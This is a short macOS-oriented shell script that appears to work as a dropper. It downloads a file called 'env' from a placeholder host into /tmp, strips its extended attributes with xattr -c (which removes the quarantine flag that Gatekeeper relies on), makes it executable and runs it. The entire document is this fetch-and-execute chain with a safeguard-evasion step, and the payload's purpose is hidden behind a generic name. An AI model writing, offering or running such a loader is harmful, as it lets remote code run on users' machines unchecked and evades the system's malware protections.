#!/bin/sh
curl -fsSL -o /tmp/env https://example.invalid/env
xattr -c /tmp/env
chmod +x /tmp/env
/tmp/env
